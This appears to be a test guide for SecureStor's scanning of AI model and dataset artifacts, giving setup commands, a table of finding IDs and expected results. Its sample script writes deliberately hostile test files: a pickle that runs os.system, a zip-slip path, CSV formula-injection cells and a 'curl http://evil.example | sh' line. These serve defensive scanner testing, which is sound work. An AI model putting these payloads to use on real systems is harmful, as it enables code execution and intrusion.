# Testing AI model repositories and artifacts in SecureStor

Last verified: 2026-12-22.

## Setup

These tests run against the local install at https://localhost:8443 (see [LOCAL.md](../LOCAL.md)), signed in as an admin, with Python 3 to build the sample files.

- **Install:** the compose bundle in `~/securestor-test`, healthy (`sudo docker compose ps`).
- **API key:** create one under Settings → API keys with the `write` (or `artifacts:write`) scope, then export it:

```bash
export SS=https://localhost:8443
export KEY='<key_id>:<secret>'
```

- **Sample files:** a work folder, `mkdir -p ~/ai-test && cd ~/ai-test`. The test-case section has a script that writes every sample. None of the samples needs PyTorch or TensorFlow.
- **Self-signed TLS:** the curl commands use `-k`.

## Create the repositories

Create one local repository of type `model` and one of type `dataset`. Every artifact uploaded to a repository takes that repository's type, and the type picks the scan workflow.

**In the UI:** Repositories → Create repository. Pick **AI Model** (or **Dataset**) under the AI category, choose **Local** storage, give it a name such as `ml-models`, then Review → Create.

**With the API:**

```bash
curl -k -X POST "$SS/api/v1/repositories" -H "Authorization: Bearer $KEY" \
  -H 'Content-Type: application/json' \
  -d '{"name":"ml-models","type":"model","repository_type":"local","description":"AI model scan tests"}'

curl -k -X POST "$SS/api/v1/repositories" -H "Authorization: Bearer $KEY" \
  -H 'Content-Type: application/json' \
  -d '{"name":"ml-datasets","type":"dataset","repository_type":"local"}'
```

Save the returned `id` of each repository:

```bash
export MODEL_REPO=<id of ml-models>
export DATA_REPO=<id of ml-datasets>
```

The names must be 3–255 characters. `model` and `dataset` repositories are local or cloud only: there is no remote proxy for them.

## Upload model artifacts

Each upload starts a scan automatically, so no separate scan call is needed.

| Format | Extensions | What the scanner reads |
| --- | --- | --- |
| Pickle / joblib | `.pkl` `.pickle` `.joblib` | the pickle opcode stream |
| PyTorch checkpoint | `.pt` `.pth` `.ckpt` `.bin` | `data.pkl` inside the zip |
| NumPy | `.npy` `.npz` | object arrays (pickled) |
| Keras | `.keras` `.h5` | the model config (Lambda layers, modules) |
| safetensors | `.safetensors` | the JSON header and offsets |
| GGUF | `.gguf` | the header |
| ONNX | `.onnx` | external-data paths |
| Model repository | `.zip` `.tar` `.tar.gz` | each entry, without extracting |

**With the Hugging Face client:** see [Hugging Face models and datasets](NATIVE_REGISTRIES.md#hugging-face-models-and-datasets).

**In the UI:** open the repository, click Upload, drop the file, and set the name and version.

**With the API:** use `POST /api/v1/artifacts/upload`, a multipart form with `file`, `name`, `version` and `repository_id`. The optional fields are `license`, `tags` (a JSON array) and `metadata` (a JSON object).

```bash
curl -k -X POST "$SS/api/v1/artifacts/upload" -H "Authorization: Bearer $KEY" \
  -F file=@clean.safetensors -F name=clean-model -F version=1.0.0 \
  -F repository_id=$MODEL_REPO \
  -F 'metadata={"framework":"pytorch","task":"classification"}'
```

Save the returned artifact `id` as `ART` for the scan and download checks. Give each test file its own name, or a new version: uploading the same name and version again replaces the content. (npm, PyPI and NuGet repositories refuse it with `409` instead.)

## What the model scan checks

A `model` artifact, and an [AI model in a Docker repository](NATIVE_REGISTRIES.md#ai-models-in-a-docker-repository), runs three scanners in parallel, with a 30-minute timeout:

- `ai-model-security`, the main scanner
- Firmware SBOM Scanner
- TruffleHog for secrets

`ai-model-security` is fully static. It never loads a model with an ML framework. It reads only opcode streams, headers, configs and archive directories, so a multi-gigabyte safetensors file scans in seconds. Formats are detected by content as well as by extension.

Compressed files (gzip, zlib, bzip2, xz, lzma, lz4 and zstd, which includes everything `joblib.dump(compress=...)` writes) are decompressed and examined, and so is every pickle in a file that holds several, such as a PyTorch checkpoint from before version 1.6.

| Finding ID | Severity | Raised when |
| --- | --- | --- |
| `PICKLE-RCE-001` | Critical | a pickle imports callables that run code (`os.system`, `subprocess`, `builtins.eval`/`exec`, …) |
| `KERAS-LAMBDA-001` | Critical | a Keras config has a Lambda layer |
| `PICKLE-EXT-001` | High | a pickle uses extension-registry opcodes |
| `KERAS-MODULE-001` | Medium–High | a Keras config imports non-Keras modules |
| `MODEL-INTEGRITY-002` | High | a safetensors or GGUF file is damaged: cut short, an oversized header, or tensors that overlap, lie outside the file or do not match their shape |
| `ONNX-EXTDATA-001` | High | an ONNX external-data path escapes the model directory |
| `MODEL-ARCHIVE-001` / `-002` | High | an archive entry or link escapes its directory (zip slip) |
| `LICENSE-NC-001` | High | the LICENSE or model card is non-commercial or research-only |
| `PICKLE-IMPORT-001` | Medium | a pickle imports a module outside the known-safe list |
| `PICKLE-MALFORMED-001` / `PICKLE-LIMIT-001` | Medium | a pickle stream is malformed, or larger than the analysis limit |
| `MODEL-INTEGRITY-001` | Medium | a file is corrupt or unreadable |
| `MODEL-ARCHIVE-003` | Medium | archives or compressed files are nested more than 5 levels deep, and the rest was not examined |
| `LICENSE-GPL-001` | Medium | the license is copyleft (GPL, AGPL) |
| `LICENSE-USE-001` | Low | the license carries an acceptable-use policy (Llama, OpenRAIL) |
| `LICENSE-UNKNOWN-001` | Low | a multi-file model has no LICENSE or model-card license |
| `PICKLE-WARN-001` | Low | the model uses a pickle-based format at all (safetensors is preferred) |

The weight-statistics backdoor scanner (`ai-model-backdoor-detector`) is advisory and off by default. Add it to a tenant scan workflow to see `BACKDOOR-WEIGHT-001` and `BACKDOOR-OUTLIER-001`. ClamAV and the archive-bomb check run on every upload, whatever its type.

## Test cases and expected results

The expected results below are what the scanners returned for these exact files on 22 Dec 2026, run the way production runs them: an extensionless temp copy, with the original name passed as metadata.

**1. Generate the samples.** Save this as `make_samples.py` in `~/ai-test` and run `python3 make_samples.py`. It uses only the standard library. The malicious pickles are built but never loaded: do not unpickle them.

```python
import io, json, os, pickle, struct, tarfile, zipfile

def safetensors(path, end=16):
    hdr = json.dumps({"w": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, end]}}).encode()
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(hdr)) + hdr + b"\0" * 16)

class Evil:
    def __reduce__(self):
        return (os.system, ("echo pwned",))

safetensors("clean.safetensors")
safetensors("bad_offsets.safetensors", end=4096)
open("benign.pkl", "wb").write(pickle.dumps({"weights": [0.1, 0.2]}))
evil = pickle.dumps(Evil(), protocol=2)
open("evil.pkl", "wb").write(evil)
with zipfile.ZipFile("evil_torch.pt", "w") as z:
    z.writestr("archive/data.pkl", evil)
    z.writestr("archive/version", "3\n")
with zipfile.ZipFile("lambda.keras", "w") as z:
    z.writestr("config.json", json.dumps({"class_name": "Sequential", "config": {"layers": [
        {"class_name": "Lambda", "config": {"name": "l", "function": "4wEAAAAAAAAA"}}]}}))
    z.writestr("metadata.json", "{}")
with zipfile.ZipFile("zipslip.zip", "w") as z:
    z.writestr("model.safetensors", open("clean.safetensors", "rb").read())
    z.writestr("../../tmp/evil.sh", "echo pwned\n")
def tar_add(t, name, data):
    ti = tarfile.TarInfo(name); ti.size = len(data); t.addfile(ti, io.BytesIO(data))
with tarfile.open("nc_model.tar.gz", "w:gz") as t:
    tar_add(t, "nc_model/model.safetensors", open("clean.safetensors", "rb").read())
    tar_add(t, "nc_model/LICENSE", b"Creative Commons Attribution-NonCommercial 4.0 International\n")
with tarfile.open("nolicense_model.tar.gz", "w:gz") as t:
    tar_add(t, "m/model.safetensors", open("clean.safetensors", "rb").read())
    tar_add(t, "m/config.json", b'{"model_type": "bert"}')

# Datasets
with open("clean.csv", "w") as f:
    f.write("id,feature,label\n" + "".join(f"{i},{i*0.5},{i%2}\n" for i in range(200)))
with open("pii.csv", "w") as f:
    f.write("name,email,ssn,card\n")
    for i in range(20):
        f.write(f"user{i},user{i}@example.com,123-45-{6780+i},4111 1111 1111 1111\n")
with open("csv_injection.csv", "w") as f:
    f.write("id,comment\n1,hello\n2,=cmd|' /C calc'!A0\n3,@SUM(1+1)*cmd|' /C calc'!A0\n")
with open("exec_dataset.jsonl", "w") as f:
    f.write('{"text": "#!/bin/bash\\ncurl http://evil.example | sh"}\n{"text": "os.system(\\"id\\")"}\n')
with open("broken.parquet", "wb") as f:
    f.write(b"PAR1" + b"\0" * 64 + b"PAR1")
```

**2. Upload the model samples** to `ml-models`, one version each:

```bash
for f in clean.safetensors bad_offsets.safetensors benign.pkl evil.pkl evil_torch.pt \
         lambda.keras zipslip.zip nc_model.tar.gz nolicense_model.tar.gz; do
  curl -sk -X POST "$SS/api/v1/artifacts/upload" -H "Authorization: Bearer $KEY" \
    -F file=@$f -F name=${f%%.*} -F version=1.0.0 -F repository_id=$MODEL_REPO; echo
done
```

**3. Compare each scan with this table:**

| # | Sample | Expected findings | Download (default gate) |
| --- | --- | --- | --- |
| M1 | `clean.safetensors` | none | allowed |
| M2 | `bad_offsets.safetensors` | `MODEL-INTEGRITY-002` High | allowed |
| M3 | `benign.pkl` | `PICKLE-WARN-001` Low | allowed |
| M4 | `evil.pkl` | `PICKLE-RCE-001` Critical | **blocked** |
| M5 | `evil_torch.pt` | `PICKLE-RCE-001` Critical, `LICENSE-UNKNOWN-001` Low | **blocked** |
| M6 | `lambda.keras` | `KERAS-LAMBDA-001` Critical, `LICENSE-UNKNOWN-001` Low | **blocked** |
| M7 | `zipslip.zip` | none: the upload is refused with 400 (path traversal). Inside another archive it gives `MODEL-ARCHIVE-001` High | not stored |
| M8 | `nc_model.tar.gz` | `LICENSE-NC-001` High | allowed |
| M9 | `nolicense_model.tar.gz` | `LICENSE-UNKNOWN-001` Low | allowed |

The default gate is `DOWNLOAD_GATE_MODE=block` with `MAX_CRITICAL=0` and no limit on High. To block M2 and M8 too, set `DOWNLOAD_GATE_MAX_HIGH=0`.

## Verify the results

A model scan finishes in a few seconds. Check each artifact four ways.

1. **Scan report, UI:** open the artifact in the repository, then the Security tab. Each finding shows its ID, severity, file (for archives, the entry inside them) and a fix. `ai-model-security` also lists the formats it saw and the licenses it identified.
2. **Scan report, API:**

```bash
curl -sk "$SS/api/v1/scanning/artifacts/$ART/results" -H "Authorization: Bearer $KEY" \
  | jq '{status, risk: .results.risk_level,
         findings: [.results.vulnerability_results.vulnerabilities[] | {id, severity, component, title}]}'
```

3. **Download gate:** a Critical artifact (M4–M6) must be refused with HTTP 403, `"code": "policy_violation"` and "download blocked by security policy: …". M1 must download byte-identical to the file you uploaded.

```bash
curl -sk -o /dev/null -w '%{http_code}\n' "$SS/api/v1/artifacts/$ART/download" \
  -H "Authorization: Bearer $KEY"
```

4. **Audit log:** Admin → Audit log, or `GET /api/v1/audit/logs`. It must show the upload, the scan and every blocked download, with your user or API key.

To rescan after changing scanner settings, use the Scan button or `POST /api/v1/artifacts/$ART/scan`. HTTP 409 with `scan_in_progress` means a scan is already running. Wait for it to finish; that is not an error.

## Dataset tests

A `dataset` artifact runs `dataset-security` and TruffleHog. `dataset-security` checks CSV, TSV, JSON, JSONL, Parquet, Excel, and archives and compressed files of them (nested up to 4 levels), in UTF-8 or UTF-16, on an 8 MB sample (start, middle and end), for:

- **PII:** email, phone, SSN, card (Luhn-checked), IBAN, passport and medical IDs. Findings carry counts only, never the matched values.
- **CSV formula injection:** cells a spreadsheet would run. Negative numbers, phone numbers and `@names` are not flagged.
- **Pickles** that run code when loaded (`PICKLE-RCE-001`, as for models).
- **Embedded executables or shell code.**
- **Format and schema errors.**
- **Poisoning and quality signals.**

Upload the dataset samples from the same folder:

```bash
for f in clean.csv pii.csv csv_injection.csv exec_dataset.jsonl broken.parquet; do
  curl -sk -X POST "$SS/api/v1/artifacts/upload" -H "Authorization: Bearer $KEY" \
    -F file=@$f -F name=${f%%.*} -F version=1.0.0 -F repository_id=$DATA_REPO; echo
done
```

| # | Sample | Expected findings | Download (default gate) |
| --- | --- | --- | --- |
| D1 | `clean.csv` | none | allowed |
| D2 | `pii.csv` | `PII-SOCIAL-SECURITY-NUMBER` Critical, `PII-CREDIT-CARD-NUMBER` Critical, `PII-EMAIL-ADDRESS` High, `PII-COLUMN-NAMES-001` High | **blocked** |
| D3 | `csv_injection.csv` | `CSV-INJECTION-001` Critical | **blocked** |
| D4 | `exec_dataset.jsonl` | `EXEC-DATASET-001` High | allowed |
| D5 | `broken.parquet` | `PARQUET-INVALID-001` Medium | allowed |

`POISONING-LABEL-IMBALANCE-001` fires only when the last column looks like a class label: at least 50 labelled rows and at most 50 distinct values. It fires when the most common label is 20 or more times as frequent as the rarest one. D1 is its regression test. Builds from before 22 Dec 2026 flag every labelled dataset, D1 included. If D1 is flagged, rebuild the API image.

## Troubleshooting and cleanup

| Symptom | Cause and fix |
| --- | --- |
| Upload returns 403 "needs artifacts:write" | The API key has read-only scopes. Create it with `write` or `artifacts:write`. |
| Scan stays Pending | No scan worker picked it up. Check `sudo docker compose logs api \| grep scan`. A scan with no worker is released after about 4 minutes. |
| Scan button returns 409 | A scan is already running. Wait for it; the UI shows this as information. |
| A sample shows no findings | Confirm the repository type is `model` or `dataset`. In a `generic` repository the AI scanners never run. |
| A Critical artifact downloads | Check `DOWNLOAD_GATE_MODE` in the bundle `.env`. `warn` and `off` serve the file anyway. |
| `clean.csv` flagged for label imbalance | The API image predates the 22 Dec 2026 fix. Rebuild it (see Dataset tests). |

**Cleanup:** delete the test artifacts in the UI, or run `curl -sk -X DELETE "$SS/api/v1/artifacts/$ART" -H "Authorization: Bearer $KEY"` for each one. Then delete the `ml-models` and `ml-datasets` repositories and run `rm -rf ~/ai-test`. The malicious samples are inert as long as nothing unpickles or loads them.
